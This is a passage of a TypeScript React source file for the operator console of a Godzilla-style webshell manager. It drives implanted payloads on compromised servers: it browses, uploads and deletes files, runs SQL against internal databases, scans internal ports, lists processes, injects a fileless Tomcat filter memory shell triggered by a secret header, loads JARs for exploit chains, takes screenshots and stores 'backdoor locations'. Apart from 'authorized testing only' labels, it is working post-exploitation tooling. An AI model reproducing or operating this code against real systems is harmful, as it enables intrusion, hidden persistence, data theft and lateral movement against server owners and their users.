        arr.sort((a, b) => (b.is_dir ? 1 : 0) - (a.is_dir ? 1 : 0) || a.name.localeCompare(b.name));
        setRows(arr);
        const nc = r.cwd || dest || "";
        setCwd(nc);
        setPathInput(nc);
      } catch {
        setErr(`Failed to parse directory: ${r.output.slice(0, 200)}`);
      }
    },
    [cwd, exec],
  );

  React.useEffect(() => {
    if (supported) void ls();
  }, [supported, ls]);

  const jpath = (n: string) => (cwd ? `${cwd.replace(/\/+$/, "")}/` : "") + n;

  const read = async (f: FileRow) => {
    const r = await exec("read", { path: jpath(f.name) });
    if (!r.ok) return void window.alert(`Read failed: ${r.error}`);
    const text = r.data_b64 ? atob(r.data_b64) : "";
    const clean = text.slice(0, 2000);
    const bad = Array.from(clean).filter((ch) => {
      const c = ch.codePointAt(0) || 0;
      return c < 32 && c !== 10 && c !== 13 && c !== 9;
    }).length;
    setPreview({
      name: jpath(f.name),
      text: bad * 10 <= clean.length ? text.slice(0, 50000) : "(Binary file; use Download to save.)",
      b64: r.data_b64,
    });
  };

  const download = (f: FileRow) => {
    if (!preview?.b64 || preview.name !== jpath(f.name))
      return void window.alert("Open this file before downloading it.");
    const bin = atob(preview.b64);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    const a = document.createElement("a");
    a.href = URL.createObjectURL(new Blob([bytes]));
    a.download = f.name;
    a.click();
  };

  const del = async (f: FileRow) => {
    if (!window.confirm(`Delete ${f.is_dir ? "directory" : "file"} ${f.name}?`)) return;
    const r = await exec("delete", { path: jpath(f.name) });
    if (!r.ok) return void window.alert(r.error);
    await ls();
  };

  const rename = async (f: FileRow) => {
    const n = window.prompt(`Rename ${f.name} to`, f.name);
    if (!n || n === f.name) return;
    const r = await exec("rename", { path: jpath(f.name), new_path: jpath(n) });
    if (!r.ok) return void window.alert(r.error);
    await ls();
  };

  const mkdir = async () => {
    const n = window.prompt("New directory name");
    if (!n) return;
    const r = await exec("mkdir", { path: jpath(n) });
    if (!r.ok) return void window.alert(r.error);
    await ls();
  };

  const touch = async () => {
    const n = window.prompt("New file name");
    if (!n) return;
    const r = await exec("write", { path: jpath(n), content: "" });
    if (!r.ok) return void window.alert(r.error);
    await ls();
  };

  const upload = async () => {
    const inp = document.createElement("input");
    inp.type = "file";
    inp.onchange = async () => {
      const f = inp.files?.[0];
      if (!f) return;
      const b64 = await new Promise<string>((res) => {
        const fr = new FileReader();
        fr.onload = () => res(String(fr.result).split(",")[1] || "");
        fr.readAsDataURL(f);
      });
      const r = await exec("write", { path: jpath(f.name), content_b64: b64 });
      if (!r.ok) return void window.alert(`Upload failed: ${r.error}`);
      await ls();
    };
    inp.click();
  };

  if (!supported)
    return (
      <div className="py-8 text-center text-sm text-zinc-500">
        {target.script_type} payload does not support file management (supported: php/jsp/jspx/py/node)
      </div>
    );

  return (
    <div className="flex h-full flex-col gap-2">
      {/* Toolbar (Godzilla file manager) */}
      <div className="flex flex-wrap items-center gap-1">
        <DBtn onClick={() => ls(cwd)} disabled={busy}>
          <RefreshCw className={`size-3.5 ${busy ? "animate-spin" : ""}`} /> Refresh
        </DBtn>
        <DBtn onClick={upload}>
          <FolderUpIcon className="size-3.5" /> Upload
        </DBtn>
        <DBtn
          onClick={() =>
            selFile && !selFile.is_dir ? download(selFile) : window.alert("Select and open a file first.")
          }
        >
          <FolderUpIcon className="size-3.5 rotate-180" /> Download
        </DBtn>
        <DBtn onClick={touch}>
          <FilePlusIcon className="size-3.5" /> New File
        </DBtn>
        <DBtn onClick={mkdir}>
          <FolderPlusIcon className="size-3.5" /> New Directory
        </DBtn>
        <DBtn onClick={() => selFile && rename(selFile)} disabled={!selFile}>
          <PencilLineIcon className="size-3.5" /> Rename
        </DBtn>
        <DBtn onClick={() => selFile && del(selFile)} disabled={!selFile} className="hover:!bg-red-900/50">
          <TrashIcon className="size-3.5" /> Delete
        </DBtn>
        <span className="mx-2 h-4 w-px bg-zinc-700" />
        <DBtn onClick={() => ls(cwd.includes("/") ? cwd.replace(/\/[^/]+$/, "") : "..")}>↑ Parent</DBtn>
        <DInput
          className="min-w-0 flex-1"
          value={pathInput}
          onChange={(e) => setPathInput(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === "Enter") void ls(pathInput);
          }}
          placeholder="Path (press Enter to navigate)"
        />
      </div>
      {err && <div className="rounded border border-red-800 bg-red-950/50 p-1.5 text-red-400 text-xs">{err}</div>}
      {/* Table */}
      <div className="min-h-0 flex-1 overflow-auto rounded border border-zinc-700">
        <table className="w-full text-xs">
          <thead className="sticky top-0 bg-zinc-800">
            <tr className="text-left text-zinc-400">
              <th className="py-1.5 pl-2">Name</th>
              <th className="w-40">Modified</th>
              <th className="w-24">Size</th>
            </tr>
          </thead>
          <tbody>
            {rows.length === 0 && (
              <tr>
                <td colSpan={3} className="py-6 text-center text-zinc-500">
                  {busy ? "Loading…" : "Empty directory (enter a path above and press Enter)"}
                </td>
              </tr>
            )}
            {rows.map((f) => (
              <tr
                key={f.name}
                className={`cursor-pointer border-zinc-800 border-b hover:bg-zinc-800/70 ${selFile?.name === f.name ? "bg-blue-900/30" : ""}`}
                onClick={() => setSelFile(f)}
                onDoubleClick={() => (f.is_dir ? ls(jpath(f.name)) : read(f))}
              >
                <td className="py-1 pl-2 font-mono">
                  {f.is_dir ? (
                    <span className="font-semibold text-blue-400">📁 {f.name}</span>
                  ) : (
                    <span className="text-zinc-200">📄 {f.name}</span>
                  )}
                </td>
                <td className="text-zinc-500">{f.mtime ? new Date(f.mtime * 1000).toLocaleString() : "-"}</td>
                <td className="text-zinc-500">{f.is_dir ? "Directory" : fmtSize(f.size)}</td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
      <div className="text-[10px] text-zinc-500">
        Double-click to enter a directory or open a file; click to select, then use the toolbar.
      </div>
      {preview && (
        <div className="space-y-1">
          <div className="text-xs text-zinc-400">Preview: {preview.name}</div>
          <DPre>{preview.text}</DPre>
        </div>
      )}
    </div>
  );
}

function fmtSize(n: number) {
  if (n < 1024) return `${n}B`;
  if (n < 1048576) return `${(n / 1024).toFixed(1)}K`;
  return `${(n / 1048576).toFixed(1)}M`;
}

// ---------- Database ----------

function DBPanel({ target }: { target: WSTarget }) {
  const [cfg, setCfg] = React.useState({
    db_type: "mysql",
    host: "127.0.0.1",
    port: "3306",
    user: "root",
    pass: "",
    db: "",
    jar_path: "",
  });
  const [sql, setSql] = React.useState("SELECT 1");
  const [result, setResult] = React.useState<{
    columns: string[];
    rows: Record<string, unknown>[];
    affected?: number;
  } | null>(null);
  const [err, setErr] = React.useState("");
  const { busy, ext } = useRunner(target);

  const run = async () => {
    setErr("");
    const r = await ext("db_exec", cfg);
    if (!r.ok) {
      setErr(r.error || r.output);
      setResult(null);
      return;
    }
    try {
      const j = JSON.parse(r.output.trim());
      if (!j.ok) {
        setErr(j.error || "SQL failed");
        setResult(null);
        return;
      }
      setResult({ columns: j.columns || [], rows: j.rows || [], affected: j.affected });
    } catch {
      setErr(`Parse failed: ${r.output.slice(0, 300)}`);
    }
  };
  const probe = async () => {
    const r = await ext("db_probe", {});
    setErr(r.ok ? r.output : r.error);
  };

  return (
    <div className="space-y-2 text-sm">
      <div className="grid grid-cols-3 gap-1 text-xs md:grid-cols-6">
        <select
          className="rounded border border-zinc-700 bg-zinc-800 p-1 text-zinc-200"
          value={cfg.db_type}
          onChange={(e) => {
            const t = e.target.value;
            let port = cfg.port;
            if (t === "mysql") port = "3306";
            else if (t === "pgsql") port = "5432";
            setCfg({ ...cfg, db_type: t, port });
          }}
        >
          <option value="mysql">mysql</option>
          <option value="pgsql">pgsql</option>
          {(target.script_type === "php" || isJavaCarrier(target)) && <option value="sqlite">sqlite</option>}
        </select>
        <DInput placeholder="host" value={cfg.host} onChange={(e) => setCfg({ ...cfg, host: e.target.value })} />
        <DInput placeholder="port" value={cfg.port} onChange={(e) => setCfg({ ...cfg, port: e.target.value })} />
        <DInput placeholder="user" value={cfg.user} onChange={(e) => setCfg({ ...cfg, user: e.target.value })} />
        <DInput
          placeholder="pass"
          type="password"
          value={cfg.pass}
          onChange={(e) => setCfg({ ...cfg, pass: e.target.value })}
        />
        <DInput
          placeholder={cfg.db_type === "sqlite" ? "Database file path" : "database"}
          value={cfg.db}
          onChange={(e) => setCfg({ ...cfg, db: e.target.value })}
        />
      </div>
      {isJavaCarrier(target) && (
        <DInput
          placeholder="Driver JAR path (file on target host; separate multiple paths with commas; use when the driver is missing from the target classpath)"
          value={cfg.jar_path}
          onChange={(e) => setCfg({ ...cfg, jar_path: e.target.value })}
        />
      )}
      <div className="flex gap-1">
        {["SHOW DATABASES", "SHOW TABLES", "SELECT version()", "SELECT user()"].map((s) => (
          <button
            type="button"
            key={s}
            className="rounded border border-zinc-700 bg-zinc-800 px-1.5 py-0.5 font-mono text-[10px] text-zinc-400 hover:text-zinc-100"
            onClick={() => setSql(s)}
          >
            {s}
          </button>
        ))}
        <DBtn className="ml-auto" onClick={probe} disabled={busy}>
          Probe config files
        </DBtn>
      </div>
      <textarea
        className="h-16 w-full rounded border border-zinc-700 bg-zinc-800 p-2 font-mono text-xs text-zinc-200"
        value={sql}
        onChange={(e) => setSql(e.target.value)}
        placeholder="SQL (runs on the target host and connects directly to its internal database)"
      />
      <DBtn onClick={run} disabled={busy}>
        <PlayIcon className="size-3.5" /> Run
      </DBtn>
      {err && (
        <div className="rounded border border-amber-800 bg-amber-950/40 p-1.5 font-mono text-amber-400 text-xs">
          {err}
        </div>
      )}
      {result && (
        <div className="max-h-64 overflow-auto rounded border border-zinc-700">
          <table className="w-full text-xs">
            <thead className="sticky top-0 bg-zinc-800">
              <tr className="text-left text-zinc-400">
                {result.columns.map((c) => (
                  <th key={c} className="py-1 pl-2">
                    {c}
                  </th>
                ))}
              </tr>
            </thead>
            <tbody>
              {result.rows.map((row) => (
                <tr key={result.columns.map((c) => String(row[c])).join("|")} className="border-zinc-800 border-b">
                  {result.columns.map((c) => (
                    <td key={c} className="truncate py-1 pl-2 font-mono text-zinc-300" title={String(row[c])}>
                      {String(row[c])}
                    </td>
                  ))}
                </tr>
              ))}
              {result.rows.length === 0 && (
                <tr>
                  <td colSpan={result.columns.length || 1} className="py-3 text-center text-zinc-500">
                    {result.affected !== undefined ? `Affected ${result.affected} rows` : "No results"}
                  </td>
                </tr>
              )}
            </tbody>
          </table>
        </div>
      )}
    </div>
  );
}

// ---------- Network Scan ----------

function NetPanel({ target }: { target: WSTarget }) {
  const [host, setHost] = React.useState("127.0.0.1");
  const [ports, setPorts] = React.useState("80,443,3306,6379,8080,8888");
  const [out, setOut] = React.useState("");
  const { busy, ext, exec } = useRunner(target);

  const scan = async () => {
    const r = await ext("net_scan", { scan_host: host, scan_ports: ports });
    if (!r.ok) return setOut(`[Failed] ${r.error}`);
    try {
      const j = JSON.parse(r.output.trim());
      setOut(`Target ${j.host} open ports: ${(j.open || []).join(", ") || "None"}`);
    } catch {
      setOut(r.output);
    }
  };
  const netstat = async () => {
    // The Java carrier reads /proc/net/tcp directly (or netstat -ano), so the target needs no netstat installed
    if (target.carrier === "java") {
      const r = await ext("net_list", {});
      if (!r.ok) return setOut(`[Failed] ${r.error}`);
      try {
        const rows = JSON.parse(r.output.trim()) as { proto: string; local: string; remote: string; state: string }[];
        setOut(
          rows
            .map(
              (x) =>
                `${(x.proto || "tcp").toUpperCase().padEnd(4)} ${String(x.local).padEnd(26)} ${String(x.remote).padEnd(26)} ${x.state}`,
            )
            .join("\n"),
        );
      } catch {
        setOut(r.output);
      }
      return;
    }
    const r = await exec("exec", {
      cmd: target.script_type === "php" ? "netstat -antp 2>/dev/null || netstat -an" : "netstat -ano",
    });
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };

  return (
    <div className="space-y-2 text-sm">
      <div className="text-xs text-zinc-500">Probe the target host’s internal network (authorized testing only).</div>
      <div className="flex gap-1">
        <DInput placeholder="Target host/IP" value={host} onChange={(e) => setHost(e.target.value)} />
        <DInput placeholder="Ports (comma-separated/ranges)" value={ports} onChange={(e) => setPorts(e.target.value)} />
        <DBtn onClick={scan} disabled={busy}>
          <PlayIcon className="size-3.5" /> Scan
        </DBtn>
        <DBtn onClick={netstat} disabled={busy}>
          netstat
        </DBtn>
      </div>
      <DPre>{out || "(Result)"}</DPre>
    </div>
  );
}

// ---------- Process Manager ----------

function ProcPanel({ target }: { target: WSTarget }) {
  const [rows, setRows] = React.useState<{ name: string; pid: string; mem?: string; state?: string }[]>([]);
  const [raw, setRaw] = React.useState("");
  const { busy, ext, exec } = useRunner(target);

  const list = async () => {
    // php goes through the proc_list plugin; the Java carrier rewrote the same thing inside the payload (reading /proc or tasklist),
    // other script languages have no matching plugin and fall back to ps/tasklist
    if (target.script_type === "php" || target.carrier === "java") {
      const r = await ext("proc_list", {});
      if (!r.ok) return setRaw(`[Failed] ${r.error}`);
      try {
        const j = JSON.parse(r.output.trim());
        setRows(
          (j.procs || []).map((p: { name: string; pid: string | number; mem?: string; state?: string }) => ({
            name: p.name,
            pid: String(p.pid),
            mem: p.mem,
            state: p.state,
          })),
        );
      } catch {
        setRaw(r.output);
      }
    } else {
      const r = await exec("exec", { cmd: "tasklist 2>/dev/null || ps aux" });
      setRaw(r.ok ? r.output : `[Failed] ${r.error}`);
    }
  };

  return (
    <div className="space-y-2 text-sm">
      <DBtn onClick={list} disabled={busy}>
        <RefreshCw className={`size-3.5 ${busy ? "animate-spin" : ""}`} /> Refresh process list
      </DBtn>
      {rows.length > 0 ? (
        <div className="max-h-96 overflow-auto rounded border border-zinc-700">
          <table className="w-full text-xs">
            <thead className="sticky top-0 bg-zinc-800">
              <tr className="text-left text-zinc-400">
                <th className="py-1 pl-2">PID</th>
                <th>Name</th>
                <th>Memory/Status</th>
              </tr>
            </thead>
            <tbody>
              {rows.map((p) => (
                <tr key={`${p.pid}-${p.name}`} className="border-zinc-800 border-b">
                  <td className="py-1 pl-2 font-mono text-zinc-300">{p.pid}</td>
                  <td className="font-mono text-zinc-200">{p.name}</td>
                  <td className="text-zinc-500">{p.mem || p.state || "-"}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      ) : null}
      {!rows && raw ? <DPre>{raw}</DPre> : null}
      {!rows && !raw ? <div className="py-6 text-center text-xs text-zinc-500">(Click Refresh to load)</div> : null}
    </div>
  );
}

// ---------- Memory Shell ----------

function MemshellPanel({ target }: { target: WSTarget }) {
  const [filterName, setFilterName] = React.useState("forangGate");
  const [gateHeader, setGateHeader] = React.useState("X-Forang");
  const [gateValue, setGateValue] = React.useState("go");
  const [out, setOut] = React.useState("");
  const { busy, ext } = useRunner(target);

  const inject = async () => {
    const r = await ext("memshell_add_filter", {
      filter_name: filterName,
      gate_header: gateHeader,
      gate_value: gateValue,
    });
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  const list = async () => {
    const r = await ext("memshell_list", {});
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  const remove = async () => {
    const n = window.prompt("Filter name to remove", filterName);
    if (!n) return;
    const r = await ext("memshell_del", { filter_name: n });
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };

  return (
    <div className="space-y-2 text-sm">
      <div className="rounded border border-amber-800 bg-amber-950/40 p-2 text-amber-400 text-xs">
        Tomcat Filter Memory Shell (godzilla style): after injection it lives in memory with no file on disk and
        disappears on restart. Trigger: request any URL with <code>{`Header: ${gateHeader}: ${gateValue}`}</code> and
        add <code>?cmd=command</code>. Authorized testing only.
      </div>
      <div className="grid grid-cols-3 gap-1">
        <DInput placeholder="Filter name" value={filterName} onChange={(e) => setFilterName(e.target.value)} />
        <DInput placeholder="Trigger header name" value={gateHeader} onChange={(e) => setGateHeader(e.target.value)} />
        <DInput placeholder="Trigger header value" value={gateValue} onChange={(e) => setGateValue(e.target.value)} />
      </div>
      <div className="flex gap-1">
        <DBtn onClick={inject} disabled={busy} className="!bg-red-900/60 hover:!bg-red-800">
          Inject memory shell
        </DBtn>
        <DBtn onClick={list} disabled={busy}>
          List filters
        </DBtn>
        <DBtn onClick={remove} disabled={busy}>
          Remove
        </DBtn>
      </div>
      <DPre>{out || "(Operation result)"}</DPre>
    </div>
  );
}

// ---------- Servlet ----------

function ServletPanel({ target }: { target: WSTarget }) {
  const [out, setOut] = React.useState("");
  const { busy, ext } = useRunner(target);
  const list = async () => {
    const r = await ext("servlet_list", {});
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  return (
    <div className="space-y-2 text-sm">
      <DBtn onClick={list} disabled={busy}>
        <RefreshCw className={`size-3.5 ${busy ? "animate-spin" : ""}`} /> List servlets / filters
      </DBtn>
      <DPre>{out || "(JSON results: servlet/filter registrations and mappings)"}</DPre>
    </div>
  );
}

// ---------- Jar ----------

function JarPanel({ target }: { target: WSTarget }) {
  const [out, setOut] = React.useState("");
  const { busy, ext } = useRunner(target);
  const upload = () => {
    const inp = document.createElement("input");
    inp.type = "file";
    inp.accept = ".jar";
    inp.onchange = async () => {
      const f = inp.files?.[0];
      if (!f) return;
      const b64 = await new Promise<string>((res) => {
        const fr = new FileReader();
        fr.onload = () => res(String(fr.result).split(",")[1] || "");
        fr.readAsDataURL(f);
      });
      const r = await ext("jar_load", { jar_b64: b64 });
      setOut(r.ok ? r.output : `[Failed] ${r.error}`);
    };
    inp.click();
  };
  return (
    <div className="space-y-2 text-sm">
      <div className="text-xs text-zinc-500">
        Upload a JAR to a temporary directory on the target host and load it with URLClassLoader (for use with memory
        shells/exploit chains). The Java carrier reports the load path and any JDBC drivers in the package. Enter the
        path in the JAR path field of the Database panel to connect directly; if the driver package is missing
        dependencies (e.g. SQLite requires slf4j), upload those too and combine the paths with commas.
      </div>
      <DBtn onClick={upload} disabled={busy}>
        <FolderUpIcon className="size-3.5" /> Upload and load JAR
      </DBtn>
      <DPre>{out || "(Result)"}</DPre>
    </div>
  );
}

// ---------- Remote Screen ----------

function ShotPanel({ target }: { target: WSTarget }) {
  const [img, setImg] = React.useState("");
  const { busy, ext } = useRunner(target);
  const shot = async () => {
    const r = await ext("screenshot", {});
    if (!r.ok || !r.data_b64)
      return void window.alert(r.ok ? "No image data (the server may have no desktop session)." : r.error);
    setImg(`data:image/png;base64,${r.data_b64}`);
  };
  return (
    <div className="space-y-2 text-sm">
      <div className="text-xs text-zinc-500">
        java.awt.Robot captures the target server screen (servers without a display may throw HeadlessException).
      </div>
      <DBtn onClick={shot} disabled={busy}>
        <CameraIcon className="size-3.5" /> Screenshot
      </DBtn>
      {img && (
        <div>
          <Image
            src={img}
            alt="Target screen"
            width={800}
            height={600}
            unoptimized
            className="max-h-96 w-auto rounded border border-zinc-700"
          />
          <a href={img} download="screenshot.png" className="text-blue-400 text-xs hover:underline">
            Download PNG
          </a>
        </div>
      )}
    </div>
  );
}

// ---------- Compress / extract ----------

/**
 * An empty target path is derived by convention, saving you from typing it every time:
 *   Archive /var/www/html → /var/www/html.zip
 *   Extract /tmp/site.zip → /tmp/site (no archive suffix → <name>_out, so it never extracts onto the archive itself)
 */
function deriveDst(op: "zip" | "unzip", src: string): string {
  const clean = src.replace(/[\\/]+$/, "");
  if (!clean) return "";
  if (op === "zip") return `${clean}.zip`;
  const stripped = clean.replace(/\.(zip|jar|war|tar|gz|tgz|7z)$/i, "");
  return stripped !== clean ? stripped : `${clean}_out`;
}

function ZipPanel({ target }: { target: WSTarget }) {
  const [src, setSrc] = React.useState("");
  const [dst, setDst] = React.useState("");
  const [out, setOut] = React.useState("");
  const [lastOp, setLastOp] = React.useState<"zip" | "unzip" | "">("");
  const { busy, ext } = useRunner(target);

  const run = async (op: "zip" | "unzip") => {
    const s = src.trim();
    if (!s) {
      setOut(
        "[Note] Enter a source path: for archiving, use a file or directory on the target host; for extraction, use an archive path.",
      );
      return;
    }
    const d = dst.trim() || deriveDst(op, s);
    if (!dst.trim()) setDst(d);
    setLastOp(op);
    const r = await ext(op, { src_path: s, dst_path: d });
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };

  return (
    <div className="space-y-2 text-sm">
      <div className="text-xs text-zinc-500">
        Archive or extract on the target host (without routing through the local machine). Directories are processed
        recursively, including empty directories; during extraction, entries that escape the destination (../ or
        absolute paths) are discarded and never written outside the target directory. You can copy paths from the File
        Manager panel.
      </div>
      <div className="grid gap-2 md:grid-cols-2">
        <div className="space-y-1">
          <span className="text-[11px] text-zinc-400">Source path</span>
          <DInput
            value={src}
            onChange={(e) => setSrc(e.target.value)}
            placeholder="/var/www/html or /tmp/site.zip"
            className="w-full"
          />
        </div>
        <div className="space-y-1">
          <span className="text-[11px] text-zinc-400">Target path (leave empty to derive)</span>
          <DInput
            value={dst}
            onChange={(e) => setDst(e.target.value)}
            placeholder={src ? deriveDst("zip", src) : "/tmp/site.zip or /tmp/out"}
            className="w-full"
          />
        </div>
      </div>
      <div className="flex flex-wrap gap-1">
        <DBtn onClick={() => run("zip")} disabled={busy}>
          <ArchiveIcon className={`size-3.5 ${busy && lastOp === "zip" ? "animate-pulse" : ""}`} /> Archive
        </DBtn>
        <DBtn onClick={() => run("unzip")} disabled={busy}>
          <FolderUpIcon className={`size-3.5 ${busy && lastOp === "unzip" ? "animate-pulse" : ""}`} /> Extract
        </DBtn>
        <DBtn
          onClick={() => {
            setDst(src ? deriveDst("zip", src) : "");
          }}
          disabled={busy || !src}
        >
          Suggest destination
        </DBtn>
      </div>
      <DPre>
        {out ||
          "(Result: archiving returns OK <bytes>; extraction returns OK <entries>. Skipped unsafe entries are listed at the end.)"}
      </DPre>
    </div>
  );
}

// ---------- PHP tools ----------

function PHPToolPanel({ target }: { target: WSTarget }) {
  const [out, setOut] = React.useState("");
  const { busy, ext } = useRunner(target);
  const run = async (op: string) => {
    const r = await ext(op, {});
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  const scan = async () => {
    const root = window.prompt("Scan root directory (blank = DOCUMENT_ROOT)", "");
    const r = await ext("php_scan", { src_path: root || "" });
    setOut(r.ok ? r.output : `[Failed] ${r.error}`);
  };
  return (
    <div className="space-y-2 text-sm">
      <div className="flex flex-wrap gap-1">
        <DBtn onClick={() => run("php_info")} disabled={busy}>
          PHP Info
        </DBtn>
        <DBtn onClick={() => run("php_writedirs")} disabled={busy}>
          Writable Directories
        </DBtn>
        <DBtn onClick={scan} disabled={busy}>
          WebShell scan
        </DBtn>
      </div>
      <DPre>{out || "(JSON results: phpinfo summary / writable directories / suspicious files)"}</DPre>
    </div>
  );
}

// ---------- Notes ----------

function NotePanel({ target }: { target: WSTarget }) {
  const [note, setNote] = React.useState(target.note || "");
  const [saved, setSaved] = React.useState(false);
  const save = async () => {
    await api.wsTargetSave({ ...target, note });
    setSaved(true);
    setTimeout(() => setSaved(false), 1500);
  };
  return (
    <div className="space-y-2 text-sm">
      <div className="text-xs text-zinc-500">
        Session notes (saved with target: access paths/credentials/backdoor locations).
      </div>
      <textarea
        className="h-48 w-full rounded border border-zinc-700 bg-zinc-800 p-2 text-xs text-zinc-200"
        value={note}
        onChange={(e) => setNote(e.target.value)}
      />
      <DBtn onClick={save}>{saved ? "Saved ✓" : "Save Notes"}</DBtn>
    </div>
  );
}
